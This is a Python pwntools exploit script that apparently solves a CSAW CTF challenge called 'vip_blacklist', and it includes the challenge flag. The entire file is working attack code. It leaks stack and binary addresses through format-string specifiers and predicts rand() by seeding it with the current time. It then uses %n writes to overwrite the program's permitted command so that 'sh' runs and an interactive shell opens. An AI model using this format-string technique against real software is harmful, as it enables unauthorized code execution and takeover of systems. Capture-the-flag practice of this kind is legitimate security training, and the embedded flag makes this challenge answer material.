from pwn import *
import sys
from ctypes import CDLL
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./vip_blacklist"
exe = ELF(_path)
libc = CDLL("libc.so.6")
_arch = 64
context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

chall = conn()

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _get_queue():
    v1 = libc.time(0)
    libc.srand(v1)
    v4 = b''
    for i in range(10):
        num = libc.rand() & 0xff
        v4 += p(num)[0:1]
    _op(b'Commands: clear exit ls', v4 + b'\n')
    _op(b'press enter.', b'queue\n')

def main():
    context.log_level = 'debug'
    payload = b'|%28$p|'
    chall.recv(timeout = 1)
    chall.sendline(payload)
    chall.recvuntil(b'Executing: |')
    target = int(chall.recvuntil(b'|')[:-1], 16) - 0x1461 + 0x4022
    print(hex(target))
    payload = b'|%27$p|'
    chall.recv(timeout = 1)
    chall.sendline(payload)
    chall.recvuntil(b'Executing: |')
    _stack = int(chall.recvuntil(b'|')[:-1], 16) - 0x80
    print(hex(_stack))

    payload = b'%16$p%' + str(0x73 - 0x10 + 2).encode() + b'c%16$n'
    payload += b'a' * 1
    payload += p(target) + p(target)
    _op(b'Commands: clear exit ls', payload + b'\n')
    chall.recv(timeout = 5)
    payload = b'%16$p%' + str(0x68 - 0x10 + 2).encode() + b'c%16$n'
    payload += b'a' * 2
    payload += p(target + 1) + p(target + 1)
    _op(b'Commands: clear exit ls s', payload + b'\n')
    chall.sendline(payload)
    chall.recv(timeout = 5)
    chall.sendline(b'sh')
    check()

#flag: csawctf{4r3_y0u_0n_7h3_b14ckl157?}

if __name__ == "__main__":
    main()
